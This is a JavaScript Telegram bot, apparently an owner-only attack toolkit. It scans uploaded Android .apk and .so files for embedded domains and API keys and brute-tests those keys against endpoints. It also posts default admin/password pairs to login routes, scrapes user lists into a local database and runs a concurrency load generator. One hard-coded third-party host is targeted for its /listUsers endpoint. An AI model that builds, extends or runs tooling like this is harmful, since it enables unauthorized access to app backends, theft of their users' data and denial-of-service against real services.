const TelegramBot = require("node-telegram-bot-api");
const config = require("./config");
const { fetchBuffer } = require("./lib/http");
const recon = require("./lib/recon");
const extract = require("./lib/extract");
const { scanSo } = require("./lib/soscan");
const { scanKeys } = require("./lib/sokeys");
const { saveResult } = require("./lib/fsutil");
const { extractUsers } = require("./lib/userfmt");
const fs = require("fs");
const path = require("path");

const bot = new TelegramBot(config.TOKEN, { polling: true });
const isOwner = (msg) => Number(msg.from && msg.from.id) === Number(config.OWNER_ID);

let lastFile = { fileId: null, name: "", chatId: null };

async function fetchTelegramFile(fileId) {
  const url = await bot.getFileLink(fileId);
  return fetchBuffer(url);
}

bot.onText(/^\/start(?:@\w+)?$/, async (msg) => {
  try {
    const text = [
      "daftar perintah:",
      "/collect <url> — recon endpoint",
      "/collectpost <url> — post probe",
      "/users <url> — ambil array user",
      "/peek <url> — lihat body mentah",
      "/keys <url> — cari key valid dari .so/.apk terakhir",
      "/scanapk <file> — scan file .apk dari panel",
      "/senddb — kirim db terbaru",
      "/deobf [key] — reply file untuk decode",
      "/load <url> <count> — concurrency test",
      "kirim .apk / .so — scan domain + key",
    ].join("\n");
    await bot.sendMessage(msg.chat.id, text);
  } catch (err) {
    console.error(err);
  }
});

bot.onText(/^\/senddb(?:@\w+)?$/, async (msg) => {
  try {
    if (!isOwner(msg)) return;
    const dir = config.DB_DIR;
    if (!fs.existsSync(dir)) {
      await bot.sendMessage(msg.chat.id, "belum ada");
      return;
    }
    const files = fs.readdirSync(dir)
      .map((name) => {
        const fullPath = path.join(dir, name);
        const stat = fs.statSync(fullPath);
        return stat.isFile() ? { fullPath, mtimeMs: stat.mtimeMs } : null;
      })
      .filter(Boolean)
      .sort((a, b) => b.mtimeMs - a.mtimeMs);
    if (files.length === 0) {
      await bot.sendMessage(msg.chat.id, "belum ada");
      return;
    }
    await bot.sendDocument(msg.chat.id, files[0].fullPath);
  } catch (err) {
    console.error(err);
    await bot.sendMessage(msg.chat.id, "belum ada").catch(() => {});
  }
});

bot.onText(/\/collect (.+)/, async (msg, match) => {
  if (!isOwner(msg)) return;
  const url = match[1].trim();
  try {
    const hasil = await recon.probe(url);
    const { jsonPath, txtPath } = saveResult("collect", hasil);
    await bot.sendDocument(msg.chat.id, jsonPath, { caption: "collect json" });
    await bot.sendDocument(msg.chat.id, txtPath, { caption: "collect txt" });
  } catch (e) {
    await bot.sendMessage(msg.chat.id, `err: ${e.message}`);
  }
});

bot.onText(/\/collectpost (.+)/, async (msg, match) => {
  if (!isOwner(msg)) return;
  const url = match[1].trim();
  const payloads = [
    { username: "admin", password: "admin" },
    { username: "admin", password: "password" },
    { username: "test", password: "test" },
    { username: "user", password: "user" },
  ];
  try {
    const hasil = await recon.postProbe(url, ["/api/login", "/login", "/api/auth"], payloads);
    const { jsonPath, txtPath } = saveResult("collectpost", hasil);
    await bot.sendDocument(msg.chat.id, jsonPath, { caption: "collectpost json" });
    await bot.sendDocument(msg.chat.id, txtPath, { caption: "collectpost txt" });
  } catch (e) {
    await bot.sendMessage(msg.chat.id, `err: ${e.message}`);
  }
});

bot.onText(/\/users (.+)/, async (msg, match) => {
  if (!isOwner(msg)) return;
  const url = match[1].trim();
  try {
    const { client } = require("./lib/http");
    const res = await client.get(url);
    const users = extractUsers(res.data);
    if (!users.length) {
      const body = typeof res.data === "string" ? res.data : JSON.stringify(res.data);
      return bot.sendMessage(
        msg.chat.id,
        `0 user, status ${res.status}\nbody: ${String(body).slice(0, 500)}`
      );
    }
    if (!fs.existsSync(config.DB_DIR)) fs.mkdirSync(config.DB_DIR, { recursive: true });
    const outPath = path.join(config.DB_DIR, `users_${Date.now()}.json`);
    fs.writeFileSync(outPath, JSON.stringify(users, null, 2));
    await bot.sendMessage(msg.chat.id, `ketemu ${users.length} user`);
    await bot.sendDocument(msg.chat.id, outPath, { caption: "users json" });
  } catch (e) {
    await bot.sendMessage(msg.chat.id, `err: ${e.message}`);
  }
});

bot.onText(/\/peek (.+)/, async (msg, match) => {
  if (!isOwner(msg)) return;
  const url = match[1].trim();
  try {
    const { client } = require("./lib/http");
    const res = await client.get(url);
    const body = typeof res.data === "string" ? res.data : JSON.stringify(res.data);
    await bot.sendMessage(msg.chat.id, `status ${res.status}\n${String(body).slice(0, 3500)}`);
  } catch (e) {
    await bot.sendMessage(msg.chat.id, `err: ${e.message}`);
  }
});

bot.onText(/\/keys (.+)/, async (msg, match) => {
  if (!isOwner(msg)) return;
  const target = match[1].trim();
  const replyDoc = msg.reply_to_message && msg.reply_to_message.document;
  const fileId = replyDoc ? replyDoc.file_id : lastFile.fileId;
  if (!fileId) {
    return bot.sendMessage(msg.chat.id, "kirim file .so/.apk dulu, atau reply file-nya");
  }
  try {
    const { client } = require("./lib/http");
    const buf = await fetchTelegramFile(fileId);
    const candidates = scanKeys(buf);
    if (!candidates.length) {
      return bot.sendMessage(msg.chat.id, "0 kandidat key dari file");
    }
    await bot.sendMessage(msg.chat.id, `nyoba ${candidates.length} kandidat key...`);
    const hits = [];
    for (const k of candidates) {
      const sep = target.includes("?") ? "&" : "?";
      const res = await client.get(`${target}${sep}key=${encodeURIComponent(k)}`);
      const body = typeof res.data === "string" ? res.data : JSON.stringify(res.data);
      if (!/invalid key/i.test(body) && !/invalid session/i.test(body) && res.status < 500) {
        hits.push({ key: k, status: res.status, body: body.slice(0, 300) });
        await bot.sendMessage(msg.chat.id, `✅ key valid: ${k}`);
        break;
      }
    }
    if (!hits.length) {
      await bot.sendMessage(msg.chat.id, "0 key valid dari kandidat file");
      return;
    }
    if (!fs.existsSync(config.DB_DIR)) fs.mkdirSync(config.DB_DIR, { recursive: true });
    const outPath = path.join(config.DB_DIR, `keys_${Date.now()}.json`);
    fs.writeFileSync(outPath, JSON.stringify(hits, null, 2));
    await bot.sendDocument(msg.chat.id, outPath, { caption: "valid keys" });
  } catch (e) {
    await bot.sendMessage(msg.chat.id, `err: ${e.message}`);
  }
});

bot.onText(/\/scanapk (.+)/, async (msg, match) => {
  if (!isOwner(msg)) return;
  const name = match[1].trim();
  try {
    const full = path.join(__dirname, name);
    if (!fs.existsSync(full)) {
      return bot.sendMessage(msg.chat.id, `file nggak ada: ${name}`);
    }
    const buf = fs.readFileSync(full);
    const hasil = extract.scanZip(buf);
    const keys = scanKeys(buf);
    const { jsonPath } = saveResult("apk_local", { ...hasil, keys });
    await bot.sendDocument(msg.chat.id, jsonPath, {
      caption: `apk scan — ${(hasil.domains || []).length} domain, ${keys.length} key`,
    });

    const list = (hasil.domains || []).slice(0, 15);
    const buttons = list.map((d) => [{ text: d, callback_data: `collect:${d}` }]);
    if (buttons.length) {
      await bot.sendMessage(msg.chat.id, "pilih domain:", {
        reply_markup: { inline_keyboard: buttons },
      });
    }

    if (keys.length) {
      const keyButtons = keys.slice(0, 15).map((k) => [
        { text: `test ${k.slice(0, 20)}`, callback_data: `keytest:${k}` },
      ]);
      await bot.sendMessage(msg.chat.id, "kandidat key (klik buat tes ke /listUsers):", {
        reply_markup: { inline_keyboard: keyButtons },
      });
    }
  } catch (e) {
    await bot.sendMessage(msg.chat.id, `err: ${e.message}`);
  }
});

bot.onText(/\/deobf(?:\s+(\S+))?/, async (msg, match) => {
  if (!isOwner(msg)) return;
  const target = msg.reply_to_message && msg.reply_to_message.document;
  if (!target) return bot.sendMessage(msg.chat.id, "reply file dulu");
  const key = match[1] || null;
  try {
    const buf = await fetchTelegramFile(target.file_id);
    const out = extract.deobf(buf.toString("utf8"), key);
    const outBuf = Buffer.from(out, "utf8");
    await bot.sendDocument(msg.chat.id, outBuf, { caption: `deobf ${outBuf.length}B` });
  } catch (e) {
    await bot.sendMessage(msg.chat.id, `err: ${e.message}`);
  }
});

bot.onText(/\/load (\S+)(?:\s+(\d+))?/, async (msg, match) => {
  if (!isOwner(msg)) return;
  const url = match[1];
  const count = match[2] ? parseInt(match[2], 10) : config.CONCURRENCY;
  try {
    const loadgen = require("./lib/loadgen");
    const r = await loadgen.run(url, count, config.CONCURRENCY);
    await bot.sendMessage(msg.chat.id, `ok ${r.ok} / err ${r.err} / total ${r.total}`);
  } catch (e) {
    await bot.sendMessage(msg.chat.id, `err: ${e.message}`);
  }
});

bot.on("document", async (msg) => {
  if (!isOwner(msg)) return;
  const name = (msg.document.file_name || "").toLowerCase();
  const isApk = name.endsWith(".apk");
  const isSo = name.endsWith(".so");
  if (!isApk && !isSo) return;
  lastFile = { fileId: msg.document.file_id, name, chatId: msg.chat.id };
  try {
    const buf = await fetchTelegramFile(msg.document.file_id);
    const hasil = isSo ? scanSo(buf) : extract.scanZip(buf);
    const keys = scanKeys(buf);
    const tag = isSo ? "so" : "apk";
    const { jsonPath } = saveResult(tag, { ...hasil, keys });
    await bot.sendDocument(msg.chat.id, jsonPath, {
      caption: `${tag} scan — ${(hasil.domains || []).length} domain, ${keys.length} key`,
    });

    const list = (hasil.domains || []).slice(0, 15);
    const buttons = list.map((d) => [{ text: d, callback_data: `collect:${d}` }]);
    if (buttons.length) {
      await bot.sendMessage(msg.chat.id, "pilih domain untuk /collect:", {
        reply_markup: { inline_keyboard: buttons },
      });
    }
  } catch (e) {
    await bot.sendMessage(msg.chat.id, `err: ${e.message}`);
  }
});

bot.on("callback_query", async (q) => {
  if (!isOwner(q)) return;
  const data = q.data || "";
  try {
    if (data.startsWith("collect:")) {
      const domain = data.slice(8);
      await bot.answerCallbackQuery(q.id, { text: "jalan..." });
      const hasil = await recon.probe(`http://${domain}`);
      const { jsonPath } = saveResult("cb", hasil);
      await bot.sendDocument(q.message.chat.id, jsonPath, { caption: domain });
      return;
    }
    if (data.startsWith("keytest:")) {
      const key = data.slice(8);
      await bot.answerCallbackQuery(q.id, { text: "tes key..." });
      const { client } = require("./lib/http");
      const base = "http://console.jhonaleystore.id:2306/listUsers";
      const res = await client.get(`${base}?key=${encodeURIComponent(key)}`);
      const body = typeof res.data === "string" ? res.data : JSON.stringify(res.data);
      const users = extractUsers(res.data);
      await bot.sendMessage(
        q.message.chat.id,
        `key ${key}\nstatus ${res.status}\nusers: ${users.length}\n${String(body).slice(0, 800)}`
      );
      return;
    }
  } catch (e) {
    await bot.sendMessage(q.message.chat.id, `err: ${e.message}`);
  }
});

console.log("bot up");
